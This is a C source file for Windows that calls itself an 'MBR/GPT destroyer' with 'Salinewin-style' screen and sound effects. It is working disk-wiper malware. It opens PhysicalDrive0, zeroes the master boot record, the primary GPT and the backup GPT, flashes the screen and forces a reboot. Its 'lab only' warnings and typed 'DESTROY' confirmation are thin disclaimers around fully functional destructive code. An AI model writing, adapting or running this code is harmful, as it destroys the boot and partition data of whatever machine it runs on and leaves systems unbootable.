#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <time.h>

void screen_effects() {
    HDC hdc = GetDC(NULL);
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);
    srand((unsigned)time(NULL));
    for (int i = 0; i < 50; i++) {
        COLORREF color = RGB(rand() % 256, rand() % 256, rand() % 256);
        HBRUSH brush = CreateSolidBrush(color);
        RECT rect = {0, 0, screenWidth, screenHeight};
        FillRect(hdc, &rect, brush);
        DeleteObject(brush);
        SetBkMode(hdc, TRANSPARENT);
        SetTextColor(hdc, RGB(255 - (rand() % 256), 255 - (rand() % 256), 255 - (rand() % 256)));
        char msg[256];
        sprintf(msg, "SYSTEM DESTROYED - LAB TEST ONLY - %d", i);
        TextOutA(hdc, screenWidth/2 - 100, screenHeight/2 - 20, msg, strlen(msg));
        Sleep(100);
    }
    ReleaseDC(NULL, hdc);
}

void audio_effects() {
    int frequencies[] = {400, 600, 800, 1000, 1200, 1000, 800, 600, 400};
    int durations[] = {200, 200, 200, 200, 200, 200, 200, 200, 400};
    for (int i = 0; i < 9; i++) {
        Beep(frequencies[i], durations[i]);
        Sleep(50);
    }
    Beep(1500, 500);
}

void display_fullscreen_message() {
    HDC hdc = GetDC(NULL);
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);
    HBRUSH blackBrush = CreateSolidBrush(RGB(0, 0, 0));
    RECT rect = {0, 0, screenWidth, screenHeight};
    FillRect(hdc, &rect, blackBrush);
    DeleteObject(blackBrush);
    SetBkMode(hdc, TRANSPARENT);
    SetTextColor(hdc, RGB(255, 0, 0));
    HFONT hFont = CreateFontA(48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                              DEFAULT_CHARSET, OUT_DEFAULT_PRECIS,
                              CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY,
                              DEFAULT_PITCH | FF_DONTCARE, "Arial");
    SelectObject(hdc, hFont);
    const char* messages[] = {
        "SYSTEM CORRUPTED",
        "MBR AND GPT DESTROYED",
        "DATA LOSS OCCURRED",
        "THIS IS A LAB TEST ONLY",
        "RESTORE FROM SNAPSHOT"
    };
    for (int i = 0; i < 5; i++) {
        FillRect(hdc, &rect, blackBrush);
        TextOutA(hdc, screenWidth/2 - 200, screenHeight/2 - 50 + i * 60, 
                 messages[i], strlen(messages[i]));
        Sleep(800);
    }
    DeleteObject(hFont);
    ReleaseDC(NULL, hdc);
}

void overwrite_mbr(HANDLE hDrive) {
    char mbr_buffer[512] = {0};
    DWORD bytesWritten = 0;
    SetFilePointer(hDrive, 0, NULL, FILE_BEGIN);
    if (WriteFile(hDrive, mbr_buffer, 512, &bytesWritten, NULL)) {
        printf("[*] MBR overwritten with zeros (sector 0).\n");
    } else {
        printf("[!] Failed to write MBR. Error: %lu\n", GetLastError());
    }
}

void overwrite_gpt(HANDLE hDrive) {
    DWORD bytesWritten = 0;
    char zero_buffer[512] = {0};
    printf("[*] Overwriting GPT structures (sectors 1-34)...\n");
    for (int sector = 1; sector <= 34; sector++) {
        SetFilePointer(hDrive, sector * 512, NULL, FILE_BEGIN);
        if (WriteFile(hDrive, zero_buffer, 512, &bytesWritten, NULL)) {
            printf("[*] Sector %d overwritten.\n", sector);
        }
        Sleep(10);
    }
}

void overwrite_backup_gpt(HANDLE hDrive, LARGE_INTEGER diskSize) {
    DWORD bytesWritten = 0;
    char zero_buffer[512] = {0};
    LARGE_INTEGER lastSector;
    lastSector.QuadPart = diskSize.QuadPart / 512;
    lastSector.QuadPart -= 34;
    printf("[*] Overwriting backup GPT (last 34 sectors)...\n");
    for (int i = 0; i <= 34; i++) {
        LARGE_INTEGER pos;
        pos.QuadPart = (lastSector.QuadPart + i) * 512;
        SetFilePointer(hDrive, pos.LowPart, &pos.HighPart, FILE_BEGIN);
        if (WriteFile(hDrive, zero_buffer, 512, &bytesWritten, NULL)) {
            printf("[*] Backup sector %lld overwritten.\n", lastSector.QuadPart + i);
        }
        Sleep(10);
    }
}

int main() {
    printf("=== MBR/GPT DESTROYER WITH SALINWIN-STYLE EFFECTS (LAB ONLY) ===\n");
    printf("WARNING: This will destroy ALL partitioning data.\n");
    printf("ONLY run on an isolated VMware test VM with NO important data.\n\n");
    
    HANDLE hDrive = CreateFileA("\\\\.\\PhysicalDrive0", 
                                GENERIC_READ | GENERIC_WRITE,
                                FILE_SHARE_READ | FILE_SHARE_WRITE,
                                NULL, OPEN_EXISTING, 0, NULL);
    
    if (hDrive == INVALID_HANDLE_VALUE) {
        printf("[!] Failed to open PhysicalDrive0. Run as Administrator.\n");
        printf("    Error: %lu\n", GetLastError());
        return 1;
    }
    
    LARGE_INTEGER diskSize;
    GetFileSizeEx(hDrive, &diskSize);
    printf("[*] Disk size: %lld bytes (%lld GB)\n", diskSize.QuadPart, 
           diskSize.QuadPart / (1024 * 1024 * 1024));
    
    printf("\n!!! DESTRUCTION CONFIRMATION !!!\n");
    printf("Type 'DESTROY' to proceed: ");
    char confirm[64];
    fgets(confirm, sizeof(confirm), stdin);
    
    if (strncmp(confirm, "DESTROY", 7) != 0) {
        printf("[*] Aborted. No changes made.\n");
        CloseHandle(hDrive);
        return 0;
    }
    
    printf("\n[*] Proceeding with destruction and effects...\n");
    screen_effects();
    audio_effects();
    display_fullscreen_message();
    overwrite_mbr(hDrive);
    overwrite_gpt(hDrive);
    overwrite_backup_gpt(hDrive, diskSize);
    FlushFileBuffers(hDrive);
    CloseHandle(hDrive);
    
    printf("\n[*] MBR and GPT destroyed.\n");
    printf("[!] The VM will NOT boot anymore.\n");
    printf("[!] Restore from VMware snapshot to recover.\n");
    
    HDC hdc = GetDC(NULL);
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);
    for (int i = 0; i < 10; i++) {
        HBRUSH brush = CreateSolidBrush(RGB(255, 0, 0));
        RECT rect = {0, 0, screenWidth, screenHeight};
        FillRect(hdc, &rect, brush);
        DeleteObject(brush);
        Sleep(200);
        brush = CreateSolidBrush(RGB(0, 0, 0));
        FillRect(hdc, &rect, brush);
        DeleteObject(brush);
        Sleep(200);
    }
    ReleaseDC(NULL, hdc);
    
    printf("\n[*] Rebooting in 5 seconds...\n");
    Sleep(5000);
    system("shutdown /r /t 0");
    return 0;
}